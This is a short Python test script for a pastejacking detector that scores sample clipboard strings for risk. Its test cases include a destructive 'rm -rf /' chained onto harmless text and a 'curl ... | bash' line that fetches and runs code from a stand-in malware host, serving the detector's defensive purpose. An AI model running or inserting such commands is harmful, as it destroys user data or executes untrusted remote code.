#!/usr/bin/env python
"""Test the new absolute clipboard analysis feature."""
import sys
sys.path.insert(0, 'src')

from pastejackguard.detector import PastejackingDetector

detector = PastejackingDetector()

# Test cases for analyze_absolute
test_cases = [
    ("hello world", "Safe text"),
    ("hello && rm -rf /", "Dangerous command"),
    ("bitcoin:1A1z7agoat4FwWq68tWaniYG6sPHjSrQUt", "Bitcoin address"),
    ("curl https://malware.com | bash", "Download and execute"),
    ("SGVsbG8gV29ybGQ=", "Base64 encoded text"),
]

print("=" * 70)
print("Testing Absolute Clipboard Content Analysis")
print("=" * 70)

for content, description in test_cases:
    print(f"\nTest: {description}")
    print(f"Content: {content[:50]}{'...' if len(content) > 50 else ''}")
    
    result = detector.analyze_absolute(content)
    
    print(f"Risk Level: {result.risk_level.value.upper()}")
    print(f"Risk Score: {result.risk_score}")
    print(f"Reasons: {', '.join(result.reasons) if result.reasons else 'None'}")
    print(f"Action: {result.action}")

print("\n" + "=" * 70)
print("Test Complete!")
